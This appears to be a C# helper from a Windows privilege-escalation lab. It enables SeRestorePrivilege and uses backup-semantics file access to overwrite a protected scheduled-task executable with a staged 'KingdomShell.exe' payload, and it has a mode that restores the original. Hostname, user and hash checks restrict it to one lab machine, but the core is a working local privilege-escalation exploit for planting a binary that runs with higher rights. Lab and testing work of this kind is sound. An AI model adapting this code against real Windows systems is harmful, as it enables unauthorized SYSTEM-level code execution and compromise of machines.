// NORTH WS01 lab-only SeRestorePrivilege write helper.
// No network operations, process spawning, credential access, or arbitrary paths.
// The only supported target is this module's protected scheduled-task executable.
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Security.Cryptography;
using Microsoft.Win32.SafeHandles;

public static class KingdomRestoreWrite
{
    const string Target = @"C:\Kingdom LPE\User Rights\SeRestorePrivilege\Protected\KingdomRestoreTask.exe";
    const string Backup = @"C:\Users\Public\Documents\KingdomRestoreTask.original.exe";
    const string Payload = @"C:\Users\Public\Documents\KingdomShell.exe";
    const string Baseline = @"C:\Windows\System32\whoami.exe";

    const uint TOKEN_QUERY = 0x0008;
    const uint TOKEN_ADJUST_PRIVILEGES = 0x0020;
    const uint SE_PRIVILEGE_ENABLED = 0x00000002;
    const uint GENERIC_WRITE = 0x40000000;
    const uint FILE_SHARE_READ = 0x00000001;
    const uint FILE_SHARE_WRITE = 0x00000002;
    const uint FILE_SHARE_DELETE = 0x00000004;
    const uint OPEN_EXISTING = 3;
    const uint FILE_FLAG_BACKUP_SEMANTICS = 0x02000000;

    [StructLayout(LayoutKind.Sequential)]
    struct LUID { public uint LowPart; public int HighPart; }

    [StructLayout(LayoutKind.Sequential)]
    struct TOKEN_PRIVILEGES
    {
        public uint PrivilegeCount;
        public LUID Luid;
        public uint Attributes;
    }

    [DllImport("kernel32.dll")]
    static extern IntPtr GetCurrentProcess();

    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool OpenProcessToken(IntPtr process, uint access, out IntPtr token);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern bool LookupPrivilegeValue(string system, string name, out LUID luid);

    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool AdjustTokenPrivileges(IntPtr token, bool disableAll,
        ref TOKEN_PRIVILEGES newState, uint length, IntPtr previous, IntPtr returnedLength);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr handle);

    [DllImport("kernel32.dll", EntryPoint = "CreateFileW", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern SafeFileHandle CreateFile(string file, uint desiredAccess, uint shareMode,
        IntPtr attributes, uint disposition, uint flags, IntPtr template);

    static byte[] ReadVerified(string path)
    {
        if (!File.Exists(path)) throw new InvalidOperationException("Missing required file: " + path);
        if ((File.GetAttributes(path) & FileAttributes.ReparsePoint) != 0)
            throw new InvalidOperationException("Refusing reparse-point file: " + path);
        byte[] bytes = File.ReadAllBytes(path);
        if (bytes.Length < 512 || bytes[0] != 0x4D || bytes[1] != 0x5A)
            throw new InvalidOperationException("Source is not a valid PE file: " + path);
        return bytes;
    }

    static string Hash(byte[] bytes)
    {
        using (SHA256 h = SHA256.Create())
            return BitConverter.ToString(h.ComputeHash(bytes)).Replace("-", "");
    }

    static void EnableRestorePrivilege()
    {
        IntPtr token;
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, out token))
            throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        try
        {
            LUID luid;
            if (!LookupPrivilegeValue(null, "SeRestorePrivilege", out luid))
                throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
            TOKEN_PRIVILEGES state = new TOKEN_PRIVILEGES();
            state.PrivilegeCount = 1;
            state.Luid = luid;
            state.Attributes = SE_PRIVILEGE_ENABLED;
            if (!AdjustTokenPrivileges(token, false, ref state, 0, IntPtr.Zero, IntPtr.Zero))
                throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
            int error = Marshal.GetLastWin32Error();
            if (error != 0)
                throw new InvalidOperationException("SeRestorePrivilege not assigned or unavailable (Win32 " + error + ")");
        }
        finally { CloseHandle(token); }
    }

    public static int Main(string[] args)
    {
        try
        {
            if (args.Length != 1 || (args[0] != "--apply" && args[0] != "--restore"))
                throw new InvalidOperationException("Usage: KingdomRestoreWrite.exe --apply | --restore");
            if (!String.Equals(Environment.MachineName, "WS01", StringComparison.OrdinalIgnoreCase) ||
                !String.Equals(WindowsIdentity.GetCurrent().Name, @"NORTH\rickon.stark", StringComparison.OrdinalIgnoreCase) ||
                WindowsIdentity.GetCurrent().IsSystem)
                throw new InvalidOperationException("Restricted to NORTH\\rickon.stark on WS01");

            if ((new DirectoryInfo(Path.GetDirectoryName(Target)).Attributes & FileAttributes.ReparsePoint) != 0)
                throw new InvalidOperationException("Protected directory is a reparse point");

            byte[] baseline = ReadVerified(Baseline);
            byte[] backup = ReadVerified(Backup);
            byte[] target = ReadVerified(Target);
            byte[] staged = ReadVerified(Payload);
            if (Hash(backup) != Hash(baseline))
                throw new InvalidOperationException("Recovery copy does not match the baseline OS executable");
            string sourceName = args[0] == "--apply" ? Payload : Backup;
            byte[] source = args[0] == "--apply" ? staged : backup;
            string expectedTargetHash = args[0] == "--apply" ? Hash(backup) : Hash(staged);
            if (Hash(target) != expectedTargetHash)
                throw new InvalidOperationException("Target file is not in the expected original or replacement state");

            // Fail closed on an unexpected file or environment before enabling the
            // restore privilege. FILE_FLAG_BACKUP_SEMANTICS performs the protected write.
            EnableRestorePrivilege();
            using (SafeFileHandle handle = CreateFile(Target, GENERIC_WRITE,
                       FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                       IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, IntPtr.Zero))
            {
                if (handle == null || handle.IsInvalid)
                    throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
                using (FileStream stream = new FileStream(handle, FileAccess.Write))
                {
                    stream.SetLength(0);
                    stream.Write(source, 0, source.Length);
                    stream.Flush(true);
                }
            }

            // An authorized overwrite is not proof of SYSTEM execution.
            if (Hash(ReadVerified(Target)) != Hash(source))
                throw new InvalidOperationException("Protected file content verification failed after write");
            Console.WriteLine(args[0] == "--apply" ?
                "NORTH_SERESTORE_PROTECTED_WRITE=PASS" :
                "NORTH_SERESTORE_ORIGINAL_BYTES_RESTORED=PASS");
            Console.WriteLine("sha256=" + Hash(source));
            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine("NORTH_SERESTORE_ERROR: " + ex.Message);
            return 1;
        }
    }
}
